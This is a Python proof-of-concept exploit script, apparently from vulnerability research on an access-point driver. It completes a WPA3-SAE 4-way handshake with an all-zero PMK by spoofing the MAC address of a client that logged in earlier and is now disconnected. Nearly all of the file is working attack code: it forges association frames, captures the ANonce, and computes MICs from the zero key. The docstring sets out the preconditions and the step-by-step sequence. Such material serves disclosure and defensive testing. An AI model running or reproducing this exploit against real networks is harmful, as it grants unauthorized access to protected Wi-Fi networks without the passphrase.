#!/usr/bin/env python3
"""A stale SAE login record lets anyone complete the 4-way handshake with PMK = 32 zero bytes.

Precondition: a real client has logged in to the WPA3-SAE network with the passphrase at some time since the access
point started, and is NOT connected now. Give that client's MAC address as --sta.

Sequence (no passphrase, no SAE exchange, no WPS element):
  1  Open System authentication from the client's address
  2  association request, RSN {AKM 8 (SAE), PMF required}, no PMKID      -> accepted (status 0) on an affected driver
  3  the access point transmits message 1 in clear; its ANonce is taken from the air
  4  message 2 with MIC computed from PMK = 0^32 and the real addresses    -> the access point answers with message 3
  5  message 4                                                             -> keys installed, port secured
Control: run with an address that never logged in; the association is refused (status 1).
If the real client is connected (with PMF), the request is answered with status 30 and has no effect.
The proof stops after message 4: it does not unwrap the group key in message 3 and sends no data.
"""
import os, sys, time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A, crypto as C


def main():
    p = A.base_parser(__doc__); a = p.parse_args()
    air = A.Air(a); ssid = a.ssid.encode(); sta = d.mac(a.sta); rsn = d.rsn(d.AKM_SAE, d.PMF_REQUIRED); air.listen()
    A.say('1 authentication status', A.open_auth(air, sta, seq=5))
    r = A.associate(air, sta, ssid, rsn, seq=6)
    A.say('2 association RSN{SAE, PMF required}, no PMKID:', 'no response seen' if r is None else 'status %d AID %d' % r)
    if a.dry_run: print('DRY-RUN messages 2 and 4 depend on the nonce received from the access point'); return
    if not r or r[0] != 0: print('RESULT: association refused (expected for an address without a stale SAE record)'); return
    m1 = A.wait_eapol(air, sta, lambda i: i & 0x0188 == 0x0088, 4.0)             # pairwise, ACK, no MIC
    if not m1: sys.exit('association accepted but no message 1 seen on the air')
    A.say('3 message 1 received over the air: ANonce %s replay %s' % (m1['nonce'].hex(), m1['replay'].hex()))
    snonce = os.urandom(32); ptk = C.ptk_sha256(bytes(32), air.bssid, sta, m1['nonce'], snonce)
    m2 = d.eapol_key(0x0108, m1['replay'], snonce, rsn); m2 = d.set_mic(m2, C.mic_aes_cmac(ptk[:16], m2))
    air.send(d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m2, seq=9), 'message 2')
    m3 = A.wait_eapol(air, sta, lambda i: i & 0x01c0 == 0x01c0, 3.0)             # MIC + Install + ACK
    if not m3: sys.exit('RESULT: no message 3; message 2 was not accepted')
    ok = C.mic_aes_cmac(ptk[:16], d.set_mic(m3['raw'], bytes(16))) == m3['mic']
    A.say('4 message 3 received (key info %#06x, %d bytes of key data); its MIC verifies under the all-zero PMK: %s' % (m3['info'], m3['kdlen'], ok))
    m4 = d.eapol_key(0x0308, m3['replay']); m4 = d.set_mic(m4, C.mic_aes_cmac(ptk[:16], m4))
    air.send(d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, m4, seq=20), 'message 4'); time.sleep(0.6)
    print('RESULT:', 'the access point completed its side of the handshake with PMK = 0^32 (message 3 authenticated with the zero-PMK key); '
          'check its log for the key-installation line' if ok else 'message 3 MIC did not verify under the zero PMK')
    air.close()


if __name__ == '__main__':
    main()
